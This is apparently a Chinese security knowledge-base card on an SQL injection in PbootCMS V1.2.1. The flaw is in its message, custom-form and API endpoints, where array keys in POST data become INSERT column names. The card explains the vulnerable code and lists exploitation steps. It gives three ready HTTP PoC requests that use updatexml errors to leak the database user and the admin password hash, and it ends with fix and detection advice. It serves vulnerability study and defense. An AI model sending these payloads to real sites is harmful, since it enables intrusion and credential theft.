---
id: web-generic-sqli-pbootcms-insert-array-key-column-injection
title: PbootCMS 留言/自定义表单 INSERT 键名注入：二维数组 POST 的数组键进 INSERT 列名列表，updatexml 报错回显 user() 与管理员哈希
type: scenario
domain: web
path: web/generic/sqli
technique: pbootcms-insert-array-key-column-injection
tags:
- sqli
- php
- pbootcms
- cms
- insert
- identifier-injection
- key-injection
- error-based
- updatexml
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1387
  verified_at: '2026-12-19T13:23:34+08:00'
  notes: 已对照原文及截图核对：Message/add、Form/add?fcode=2、api addmsg/addform 的二维数组键进 INSERT 列名位置、updatexml 报错回显与原文一致；将 API payload 中 contentl 笔误按截图13回显（INSERT INTO ay_message content）修正为 content；与同文 GET 键名 WHERE 注入卡属不同 sink 非重复；原文版本 PbootCMS-V1.2.1 为审计测试版本，未声明受影响区间，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-pbootcms-insert-array-key-column-injection/
draft: false
kb_aliases:
- PbootCMS 留言 INSERT 注入
- PbootCMS 二维数组键名注入
- PbootCMS contacts 数组键注入
- PbootCMS api addmsg 注入
- PbootCMS 自定义表单注入
- ay_message 注入
---

## 一句话结论

PbootCMS（原文审计/实测 V1.2.1）前台留言 `Message/add`、自定义表单 `Form/add?fcode=N` 以及 API 的 `cms/addmsg`、`cms/addform`，都按数据库表单字段名从 `$_POST` 取值后写入 `$data[$value->name] = post($value->name)`；若把该字段用二维数组形式提交（`contacts[<键>]=<值>`），`post()` 返回的是整个数组，其数组键最终被 `insert()` 拼进 `INSERT INTO ... (<键1>,<键2>) VALUES (...)` 的列名位置（只加了反引号、无白名单），攻击者用 `` ` `` 闭合列名列表并内联 `VALUES (... updatexml(...))`、`-- ` 注释余下 SQL，即可报错注入读 `user()`、`ay_user` 的 username:password。

## 原理

- **入口逻辑（前台留言）**：`apps/home/controller/MessageController.php::add()`：`$form = $this->model->getFormField(1)` 取留言表单字段；`foreach ($form as $value)` 里 `$field_data = post($value->name)`，是数组时只做 `implode(',', $field_data)` 给 `$mail_body` 用，但 `$data[$value->name] = post($value->name)` 赋给 `$data` 的仍是原数组；随后 `$this->model->addMessage($data)` → `ParserModel::addMessage` → `parent::table('ay_message')->autoTime()->insert($data)`。
- **键名进入 SQL 标识符位置**：`insert($data)` 对关联数组展开时，把每一层的键作为列名、值作为列值拼 SQL；二维数组的键（如 `contacts[content`,`create_time`,`update_time`) VALUES ('1','1',1 and updatexml(1,concat(0x3a,user()),1) );-- a]`）被反引号包裹后拼成：
  `INSERT INTO ay_message (`content`,`create_time`,`update_time`) VALUES ('1','1',1 and updatexml(1,concat(0x3a,user()),1) );-- a`) SELECT ...`（截图回显语句）。
  即 `content` 后的反引号闭合了当前标识符，`,` 列出更多列名，`)` 结束列名列表，随后自带 `VALUES (...)` 执行 updatexml 子查询，`-- ` 注释掉框架追加的剩余部分。
- **同一 sink 的其它入口**：
  - 前台自定义表单 `apps/home/controller/FormController.php::add()`：`?fcode=2` 的 `$form = getFormField($fcode)`、`$data[$value->name] = post($value->name)`，`$this->model->addForm($value->table_name, $data)` → `parent::table($table)->insert($data)`；payload `tel[tel`) VALUES ( 1 and updatexml(1,concat(0x3a,user()),1) );-- a]=...` → `INSERT INTO ay_diy_telephone (`tel`) VALUES ( 1 and updatexml(...));-- a`) SELECT ...`。该入口要求后台已建好 fcode≠1 的自定义表单（`ay_form` 表有 `fcode=2`、`table_name=ay_diy_telephone` 的记录，并有 `tel` 字段）；`fcode=1` 会被直接拒绝（留言请走专用地址）。
  - API `apps/api/controller/CmsController.php::addmsg()` / `addform()`：逻辑同上，`$this->model->addMessage($table,$data)` → `parent::table('ay_message')->insert($data)`；要求后台开启 API 且 `API 强制认证` 为禁用，或持有 api_appid/api_secret。payload 形如 `contacts[content`) VALUES ( updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1) );-- a]=111`。
- **为什么能回显**：PbootCMS 把 SQL 错误连同完整语句输出到页面（`执行SQL发生错误！错误：XPATH syntax error: ':root@localhost' 语句：INSERT INTO ...`），所以 `updatexml` 报错注入可直接回显 `user()`，或子查询 `concat(0x23,username,0x3a,password,0x23) FROM ay_user` 得到管理员账号与密码哈希（截图回显 `~#admin:14e1b600b1fd579f47433b88...`）。API 入口以 JSON 的 `"data"` 字段返回同一段错误与语句。
- **前置校验不拦**：`time()-session('lastsub')<10` 限频只看 session；验证码 `message_check_code` 关闭时不校验（或通过验证码即可）；表单字段名必须与 `getFormField()` 返回的字段一致才能进入 `$data`（如 `contacts`、`content`、`mobile`、`tel`），字段不存在则 `$data` 里没有该键。

## 触发条件

- 目标为 PbootCMS（原文 V1.2.1 源码审计与本地实测），前台留言功能开启（默认）；
- 能通过留言/表单的验证码（若开启）与 10 秒提交间隔；
- Form/add 入口需后台存在 fcode≠1 的自定义表单（含字段名，如 `tel`）；API 入口需后台开启 API 且关闭强制认证或持有 appid/secret；
- POST 参数名允许含反引号、逗号、括号、空格、分号等字符（PHP 对参数名解码后不做过滤），表单字段可以数组形式提交（`字段名[键]=值`）。

## 利用步骤

1. 访问留言页面/自定义表单页，抓包确定字段名（留言默认 `contacts`、`content`、`mobile` 等；Form/add 用 `fcode` 指定的表单字段，如 `tel`）。
2. 构造二维数组 POST：参数名 = `字段名` + `[` + `content`,`create_time`,`update_time`) VALUES ('1','1',1 and updatexml(1,concat(0x3a,user()),1) );-- a` + `]`，值随意。
3. `POST /index.php/Message/add`（或 `/index.php/Form/add?fcode=2`、`/api.php/cms/addmsg`、`/api.php/cms/addform?fcode=1`）。
4. 从返回的 `XPATH syntax error` 读回显；把 updatexml 里的 `user()` 换成 `(SELECT/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1)` 读管理员哈希；语句中空格被系统转成 `_`，用 `/**/` 代替空格。

## PoC

```http
POST /index.php/Message/add HTTP/1.1
Content-Type: application/x-www-form-urlencoded

contacts[content`,`create_time`,`update_time`) VALUES ('1','1',1 and updatexml(1,concat(0x3a,user()),1) );-- a]=123123123&content=11&mobile=22
```

回显（截图）：`执行SQL发生错误！错误：XPATH syntax error: ':root@localhost' 语句：INSERT INTO ay_message (`content`,`create_time`,`update_time`) VALUES ('1','1',1 and updatexml(1,concat(0x3a,user()),1) );-- a` ...`

API 变体（读管理员哈希）：

```http
POST /api.php/cms/addmsg HTTP/1.1
Content-Type: application/x-www-form-urlencoded

contacts[content`) VALUES ( updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,username,0x3a,password,0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1) );-- a]=111&mobile=111&content=111
```

```http
POST /index.php/Form/add?fcode=2 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

tel[tel`) VALUES ( 1 and updatexml(1,concat(0x3a,user()),1) );-- a]=23123123
```

## 变体与关联

- 同类“键名/列名进 INSERT”卡：[[web-generic-sqli-lmxcms-insert-column-key-values-injection]]（lmxcms 前台留言，POST 参数名直接当列名）、[[web-generic-sqli-php-arr2sql-array-key-update-injection]]（UPDATE 列名）；本卡区别是 PbootCMS 的二维数组键 + 反引号闭合 + `-- ` 注释 + updatexml 报错回显，入口为留言/自定义表单/API 四个控制器。
- 同一 PbootCMS 的另一 GET 键名注入：[[web-generic-sqli-pbootcms-get-key-where-ext-search-injection]]（ext_ 前缀与搜索/api 的 $_GET 键名进 WHERE）。
- 关联 [[web-generic-sqli-pbootcms-tag-list-filter-union-admin-hash]]：同一 CMS 但不同版本/不同 sink（模板标签 filter 左值 UNION 注入）。

## 检测与防御

- 修：insert 前对 `$data` 做字段白名单（只允许 `getFormField()` 返回的字段名）并强制 `is_string`，对数组值拒绝或序列化；键名不得进入 SQL 标识符；使用参数化/预编译，列名用映射而非用户输入。
- 关：关闭页面 SQL 报错回显（用统一错误页，详细错误写日志）；开启 API 强制认证；生产关闭留言/自定义表单不需要的功能。
- 检测：请求体出现 `字段名[...` 的二维数组参数、参数名内含反引号/逗号/括号/updatexml/`--`；页面响应出现 `XPATH syntax error`、`执行SQL发生错误`。
